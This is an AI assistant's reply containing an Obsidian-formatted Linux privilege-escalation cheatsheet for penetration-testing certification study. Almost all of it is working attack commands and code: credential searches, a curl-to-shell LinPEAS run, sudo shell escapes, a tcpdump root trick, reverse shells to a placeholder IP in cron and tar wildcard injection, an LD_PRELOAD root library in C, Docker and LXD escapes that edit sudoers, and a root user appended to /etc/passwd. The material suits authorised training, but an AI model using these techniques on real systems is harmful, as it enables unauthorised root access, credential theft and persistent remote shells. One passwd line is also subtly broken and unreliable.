Here is the **"Best of Both Worlds"** version for your **Linux Privilege Escalation** notes. I have integrated every single command, C code snippet, and edge-case technique from both your raw notes and the uploaded HTB PDF (including the `tcpdump` sudo trick, `tmux` socket hijacking, `lsblk` checks, and `screen` version checks) into a clean, highly actionable Obsidian format.

---

```markdown
tags:
  - cpts
  - penetration-testing
  - linux-privilege-escalation
  - post-exploitation
  - cheatsheet
date: "2026-09-23"
status: complete
difficulty: intermediate

# Linux Privilege Escalation (CPTS Master Cheatsheet)

> [!ABSTRACT] Goal
> Elevate privileges from a standard user to `root` by exploiting misconfigurations, vulnerable binaries, weak file permissions, container escapes, and kernel flaws.

> [!CAUTION] Rule
> **⚠️ Always stabilize your shell first.** Before running enumeration scripts or compiling exploits, upgrade your dumb shell to a fully interactive TTY to prevent breaking the terminal during exploitation.

---

## 📋 Phase 1: Initial Enumeration & Situational Awareness

### Quick Wins & System Info
```bash
# Identity & Sudo Rights (The most critical first step)
id && whoami
sudo -l                    # Look for NOPASSWD entries and env_keep variables
sudo -V                    # Check sudo version (< 1.8.28 = CVE-2019-14287)

# System & Kernel Information
uname -a                   # Kernel version (crucial for kernel exploits)
cat /etc/os-release        # OS version
cat /etc/lsb-release       # Alternative OS version check
cat /proc/version
hostname

# Users, Groups & Active Sessions
cat /etc/passwd            # Look for UID 0 duplicates or writable passwd file
cat /etc/group
getent passwd | awk -F: '$3 >= 1000 { print $1 }'   # Human users only
ps aux | grep root         # Processes running as root
ps au                      # Currently logged-in users
```

### File System, History & Sensitive Files
```bash
# History Files (Goldmines for passwords)
history
cat ~/.bash_history
cat ~/.mysql_history
cat ~/.nano_history

# Searching for Credentials & Configs
grep -ri "password\|passwd\|DB_PASS\|secret\|api_key" /home/ /var/www/ /etc/ 2>/dev/null --include="*.conf" --include="*.php" --include="*.env"
cat /var/www/html/wp-config.php       # WordPress DB creds
cat /var/www/html/.env

# SSH Keys & Unmounted Drives
ls -la ~/.ssh/
find / -name "id_rsa" -o -name "id_dsa" 2>/dev/null
lsblk                      # Check for unmounted file systems/backup drives (PDF addition)

# Shared tmux Sockets (PDF addition)
# If a root user left a tmux session open with a world-writable socket:
tmux -S /shareds new -s debugsess      # Hijack the shared socket
```

### Automated Enumeration Tools
> [!TIP] Run these to get a baseline, but always manually verify their findings.
```bash
# LinPEAS – most comprehensive
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
./linpeas.sh -a 2>&1 | tee linpeas_all.txt

# pspy – monitor processes without root (crucial for catching cron jobs)
./pspy64 -pf -i 1000

# Linux Smart Enumeration (lse) & Lynis
./lse.sh -l1
./lynis audit system       # System audit tool (PDF addition)
```

---

## 💥 Phase 2: Exploitation Vectors

### 🎫 1. SUID/SGID & Capabilities
```bash
# Find SUID/SGID binaries (Cross-reference with GTFOBins)
find / -perm -u=s -type f 2>/dev/null
find / -perm -g=s -type f 2>/dev/null
# Common exploitable: find, vim, python, perl, nmap, awk, bash, cp, more, less, nano

# Example: bash SUID
bash -p    # Gives bash with EUID = 0

# Linux Capabilities (Grant elevated privileges without full SUID)
getcap -r / 2>/dev/null
# Dangerous: cap_setuid+ep, cap_net_raw, cap_dac_override

# Example: python3 with cap_setuid
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
```

### 🛡️ 2. Sudo Misconfigurations & CVEs
```bash
# GTFOBins Abuses (if sudo -l allows them)
sudo vim -c ':!/bin/bash'
sudo python3 -c 'import os; os.system("/bin/bash")'
sudo find . -exec /bin/bash \; -quit

# CVE-2019-14287 (sudo < 1.8.28) – bypass sudo user restriction
sudo -u#-1 /bin/bash

# tcpdump -z trick (PDF addition)
# If you have sudo rights for tcpdump, use the -z (post-rotate command) flag to execute a script as root
echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' > /tmp/.test
chmod +x /tmp/.test
sudo /usr/sbin/tcpdump -ln -i ens192 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
/tmp/bash -p
```

### ⏰ 3. Cron Jobs & Wildcard Injection
```bash
# Enumerate Cron Jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l

# Writable Scripts: If a root cron runs a script you can write to:
echo 'bash -i >& /dev/tcp/<IP>/4444 0>&1' >> /path/to/script.sh

# Wildcard Injection (tar/rsync)
# If root cron runs: tar -czf backup.tar.gz * in a directory you control:
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh privesc.sh'
echo 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1' > privesc.sh
chmod +x privesc.sh
```

### 🛤️ 4. PATH, RUNPATH & Shared Library Hijacking
```bash
# PATH Hijacking (SUID binary calls relative command like "service" or "ps")
strings /usr/local/bin/suid_binary | grep -v '/'
export PATH=/tmp:$PATH
echo -e '#!/bin/bash\nbash -p' > /tmp/service
chmod +x /tmp/service
/usr/local/bin/suid_binary

# LD_PRELOAD Abuse (Requires sudo -l to show `env_keep += LD_PRELOAD`)
cat > /tmp/root.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
EOF
gcc -fPIC -shared -o /tmp/root.so /tmp/root.c -nostartfiles
# Note: You are borrowing the root permission of the allowed command (e.g., apache2, openssl)
sudo LD_PRELOAD=/tmp/root.so /usr/sbin/apache2 restart

# RUNPATH Hijacking (Binary looks for libs in a writable directory)
readelf -d /usr/local/bin/<binary> | grep -i runpath
# If RUNPATH points to /home/user/lib, place a malicious .so with a constructor there.

# Writable /etc/ld.so.conf
ls -la /etc/ld.so.conf.d/
echo "/tmp/libs" > /etc/ld.so.conf.d/00-exploit.conf
sudo ldconfig    # If you have sudo rights for ldconfig
```

### 🐳 5. Container Escapes (Docker & LXD)
```bash
# Docker Group Escape (Instant root via host filesystem mount)
id | grep docker
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# OR add your user to sudoers via container:
docker run -v /:/mnt --rm alpine sh -c 'echo "<user> ALL=(ALL) NOPASSWD:ALL" >> /mnt/etc/sudoers'

# LXD / LXC Group Escape
# 1. Build alpine image on attacker: git clone https://github.com/saghul/lxd-alpine-builder && ./build-alpine
# 2. Transfer to target and import:
lxc image import ./alpine-v3.x-x86_64-*.tar.gz --alias alpine_img
lxc init alpine_img privesc -c security.privileged=true
lxc config device add privesc mydevice disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
# Inside container: chroot /mnt/root bash
```

### 📂 6. NFS `no_root_squash` & Writable `/etc/passwd`
```bash
# NFS no_root_squash (Root on client = Root on NFS server)
showmount -e <TARGET-IP>
sudo mount -t nfs <TARGET-IP>:/share /mnt/nfs_exploit -o nolock
sudo cp /bin/bash /mnt/nfs_exploit/bash_suid
sudo chmod +s /mnt/nfs_exploit/bash_suid
# On target: /share/bash_suid -p

# Writable /etc/passwd (Old-school but effective)
ls -la /etc/passwd
echo 'newroot:$(openssl passwd hacked):0:0:root:/root:/bin/bash' >> /etc/passwd
su newroot    # Password: hacked
```

### 💣 7. Kernel Exploits
> [!WARNING] Use as a last resort. Kernel exploits can easily crash the system (Kernel Panic).
```bash
# Common: DirtyCow (3.x), PwnKit (CVE-2021-4034), DirtyPipe (5.8.0)
# PwnKit (pkexec < 0.105)
ls -la /usr/bin/pkexec
# Download and run PoC from: https://github.com/ly4k/PwnKit

# Screen version check (PDF addition)
screen -v    # v4.5.0 has a local privesc CVE
```

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

### Stabilizing the Shell
```bash
# Upgrade dumb shell to interactive TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Press Ctrl+Z to background
stty raw -echo; fg
# Press Enter twice
export TERM=xterm
stty rows 40 columns 120
```

### Cleanup (Crucial for Stealth)
> [!CAUTION] Do not leave a mess!
> - **Remove SUID bits:** `chmod -s /tmp/bash` or `/share/bash_suid`.
> - **Delete dropped files:** `rm /tmp/root.so /tmp/root.c /tmp/.test`.
> - **Revert PATH:** `export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`.
> - **Remove added users:** `sed -i '/newroot/d' /etc/passwd`.

---

## 🗺️ Exam Mental Model

```text
Linux PrivEsc Triage Flow
 ├── Enum ➔ sudo -l ➔ uname -a ➔ SUID/Caps ➔ pspy (Crons)
 ├── Sudo/CVEs ➔ GTFOBins ➔ LD_PRELOAD ➔ tcpdump -z ➔ PwnKit
 ├── Paths/Libs ➔ PATH Hijack ➔ RUNPATH ➔ ld.so.conf
 ├── Containers ➔ Docker (-v /:/mnt) ➔ LXD (Alpine builder)
 ├── File System ➔ Writable /etc/passwd ➔ NFS no_root_squash ➔ Wildcard tar
 └── Kernel ➔ DirtyPipe / DirtyCow (Last Resort!)
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Logs/Auditing) | Mitigation |
|---|---|---|
| **SUID/Capabilities** | Auditd logging `execve` on non-standard SUID binaries. | Minimize SUID binaries. Use capabilities sparingly. Monitor `getcap` changes. |
| **Sudo/LD_PRELOAD** | `auth.log` showing `sudo` executions, Auditd logging `LD_PRELOAD`. | Restrict `sudo` to specific binaries, never use `ALL`. Remove `env_keep` for `LD_PRELOAD`. |
| **Container Escapes** | EDR detecting `nsenter` or unexpected mounts of `/` inside containers. | Never run containers as `root`. Do not add users to `docker` or `lxd` groups. Use rootless containers. |
| **Cron Wildcards** | Auditd logging `tar` or `rsync` execution with `--checkpoint` flags. | Never use wildcards (`*`) in root cron jobs. Use absolute paths for all binaries in crontabs. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **`sudo -l` is King:** 80% of CPTS Linux PrivEsc boxes start with a weird `sudo` permission. Always check GTFOBins immediately. If you see `env_keep += LD_PRELOAD`, you have won.
> 2. **pspy is Mandatory:** If you don't have read access to `/etc/crontab`, upload `pspy64` and wait. You will catch root running writable scripts or vulnerable `tar` wildcard commands.
> 3. **Container Groups = Root:** If your user is in the `docker` or `lxd` group, stop looking for kernel exploits. Just mount the host filesystem and add yourself to `/etc/sudoers`.
> 4. **Stabilize Before You Escalate:** Trying to run complex Python/C exploits or interactive tools like `vim` from a dumb reverse shell will fail and lock you out. Always upgrade your TTY first.

---

## 🔗 Related Topics
- [[Windows Privilege Escalation]]
- [[File Inclusion (LFI/RFI)]]
- [[Active Directory Enumeration]]
- [[Pivoting and Tunneling]]

---

## 🧪 Practice
- [ ] Exploit a `sudo` permission for `apache2` using the `LD_PRELOAD` C code technique.
- [ ] Identify a root cron job using `tar *` and exploit it using the `--checkpoint-action` wildcard injection.
- [ ] Escape a Docker container by mounting the host root filesystem (`-v /:/mnt`) and modifying the host's `/etc/passwd`.
- [ ] Compile and execute the PwnKit (CVE-2021-4034) exploit on a vulnerable Ubuntu target.
- [ ] Exploit an NFS share with `no_root_squash` by copying `/bin/bash`, setting the SUID bit, and executing it with `-p`.
```